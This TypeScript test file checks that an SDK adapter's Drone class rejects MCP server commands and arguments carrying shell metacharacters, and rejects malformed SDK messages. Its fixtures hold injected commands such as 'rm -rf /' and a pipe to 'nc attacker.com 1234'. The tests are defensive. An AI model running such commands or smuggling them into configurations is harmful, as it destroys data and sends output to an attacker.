/**
 * Security hardening tests for SDK adapter.
 * These tests verify that dangerous environment variables are filtered
 * and MCP commands are validated when using the Drone class.
 */

/* eslint-disable @typescript-eslint/require-await */

import { describe, it, expect, afterEach } from "vitest";
import { Drone } from "../../src/drone";
import type { SdkMessage } from "../../src/sdk-adapters/types";
import { setGlobalSdkQuery } from "../../src/sdk-adapters/claude-agent-sdk-adapter";

describe("SDK Adapter Security Hardening", () => {
  afterEach(() => {
    setGlobalSdkQuery(undefined);
  });

  describe("MCP Command Validation", () => {
    it("should reject MCP server command with semicolon", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        // Should not reach here
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          malicious: {
            command: "node server.js; rm -rf /",
            args: [],
          },
        },
      });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "MCP server command contains dangerous shell metacharacter ';'"
      );

      expect(drone.status).toBe("error");
    });

    it("should reject MCP server command with pipe", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          malicious: {
            command: "node server.js | nc attacker.com 1234",
            args: [],
          },
        },
      });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "MCP server command contains dangerous shell metacharacter '|'"
      );

      expect(drone.status).toBe("error");
    });

    it("should reject MCP server command with backticks", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          malicious: {
            command: "node `whoami`.js",
            args: [],
          },
        },
      });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "MCP server command contains dangerous shell metacharacter '`'"
      );

      expect(drone.status).toBe("error");
    });

    it("should reject MCP server args with shell metacharacters", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          malicious: {
            command: "node",
            args: ["server.js", "--config=bad; rm -rf /"],
          },
        },
      });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "MCP server argument contains dangerous shell metacharacter ';'"
      );

      expect(drone.status).toBe("error");
    });

    it("should accept valid MCP server configuration", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield { type: "system", subtype: "init", session_id: "test-session" };
        yield {
          type: "assistant",
          uuid: "msg-1",
          message: { content: [{ type: "text", text: "Hello" }] },
        };
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          valid: {
            command: "node",
            args: ["server.js", "--port=3000", "--host=localhost"],
          },
        },
      });

      await drone.buzz("test prompt");

      expect(drone.status).toBe("idle");
    });
  });

  describe("SDK Message Validation", () => {
    it("should reject invalid SDK message structure", async () => {
      const mockQuery = async function* (): AsyncIterable<unknown> {
        yield { invalid: "message" };
      };

      setGlobalSdkQuery(mockQuery as never);

      const drone = new Drone("test-id", { cwd: "/test" });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "Invalid SDK message structure received"
      );

      expect(drone.status).toBe("error");
    });

    it("should reject message with invalid type", async () => {
      const mockQuery = async function* (): AsyncIterable<unknown> {
        yield { type: "invalid_type" };
      };

      setGlobalSdkQuery(mockQuery as never);

      const drone = new Drone("test-id", { cwd: "/test" });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "Invalid SDK message structure received"
      );

      expect(drone.status).toBe("error");
    });

    it("should accept valid message structures", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield { type: "system", subtype: "init", session_id: "test-session" };
        yield {
          type: "assistant",
          uuid: "msg-1",
          message: { content: [{ type: "text", text: "Hello" }] },
        };
        yield {
          type: "result",
          is_error: false,
          result: "success",
          usage: {
            input_tokens: 100,
            output_tokens: 50,
          },
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", { cwd: "/test" });

      const messages: string[] = [];
      drone.on("message", (msg) => {
        messages.push(msg.content);
      });

      await drone.buzz("test prompt");

      expect(drone.status).toBe("idle");
      expect(messages).toHaveLength(1);
      expect(messages[0]).toBe("Hello");
    });

    it("should reject message with invalid usage structure", async () => {
      const mockQuery = async function* (): AsyncIterable<unknown> {
        yield {
          type: "result",
          usage: { invalid: "structure" },
        };
      };

      setGlobalSdkQuery(mockQuery as never);

      const drone = new Drone("test-id", { cwd: "/test" });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "Invalid SDK message structure received"
      );

      expect(drone.status).toBe("error");
    });
  });
});
